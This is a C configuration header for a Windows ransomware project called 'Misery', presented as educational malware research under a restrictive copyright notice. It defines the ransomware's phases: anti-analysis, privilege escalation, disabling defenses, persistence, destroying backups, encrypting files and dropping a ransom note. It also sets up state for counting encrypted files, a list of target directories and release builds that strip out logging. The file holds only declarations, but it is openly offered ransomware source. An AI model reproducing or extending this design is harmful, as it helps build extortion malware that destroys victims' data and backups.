/*Author: Jahanzaib Ashraf Mir
Kashmir
CSE GRAD W/S in Cybersecurity
Malware Researcher | Cybersecurity Engineer | Hacker
Copyright © 2026. All Rights Reserved.

This educational script and software is designed
strictly for academic research and defensive analysis.
No part of this script may be reproduced, published, distributed, modified,
sold, rebranded, or executed on any unauthorized systems, networks, or servers,
by any means or in any form, without prior written permission of the copyright owner.

Unauthorized use, deployment, or duplication is strictly prohibited and may result
in severe legal action under applicable copyright and computer crime statutes.

THIS SOFTWARE IS PROVIDED "AS IS" FOR EDUCATIONAL PURPOSES ONLY.
The author assumes zero liability and no responsibility for any misuse, damage,
data loss, or illegal activity resulting from the execution of this code.
Execution against non-consenting target systems is strictly illegal.*/

#ifndef MISERY_CONFIG_H
#define MISERY_CONFIG_H

#include "fileops.h"
#include <windows.h>
#include <stdbool.h>
#include <time.h>

/* Uncomment for debug builds with full console logging.
   When undefined (release), MiseryLog compiles to nothing —
   the compiler eliminates all format string references. */
/* #define MISERY_DEBUG */

#define MISERY_VERSION    "3.2"
#define MISERY_BUILD_DATE __DATE__
#define MISERY_MAX_PATH   32768
#define MISERY_MAX_TARGETS 10000
typedef enum {
    PHASE_INIT = 0,
    PHASE_ANTI_ANALYSIS,
    PHASE_PRIVILEGE_ESCALATION,
    PHASE_DEFENSE_DISABLE,
    PHASE_PERSISTENCE,
    PHASE_BACKUP_DESTROY,
    PHASE_ENCRYPTION,
    PHASE_RANSOM_NOTE,
    PHASE_CLEANUP,
    PHASE_COMPLETE,
    PHASE_ERROR
} MISERY_PHASE;

typedef struct {
    MISERY_PHASE currentPhase;
    MISERY_PHASE lastPhase;
    bool         phaseSuccess[PHASE_ERROR + 1];
    DWORD        lastError;
    HANDLE       hMutex;
    HANDLE       hLogFile;
    SYSTEMTIME   startTime;
    SYSTEMTIME   currentTime;
    DWORD        filesEncrypted;
    DWORD        filesFailed;
    ULONGLONG    bytesEncrypted;
    DWORD        executionTimeMs;
} MISERY_GLOBAL_CTX;

extern MISERY_GLOBAL_CTX g_misery_ctx;
extern const char       *g_target_dirs[];

typedef enum {
    MISERY_LOG_INFO,
    MISERY_LOG_WARN,
    MISERY_LOG_ERROR
} MISERY_LOG_LEVEL;

#ifdef MISERY_DEBUG
void MiseryLog(MISERY_LOG_LEVEL level, const char *fmt, ...);
void MiseryReportStats(void);
#else
#define MiseryLog(...) ((void)0)
#define MiseryReportStats() ((void)0)
#endif

bool MiseryPhaseTransition(MISERY_PHASE newPhase, bool success);
bool MiseryInitContext(void);
void MiseryCleanupContext(void);
bool MiseryRunDecrypt(const char *key, FILEOPS_STATS *outStats);

#endif /* MISERY_CONFIG_H */
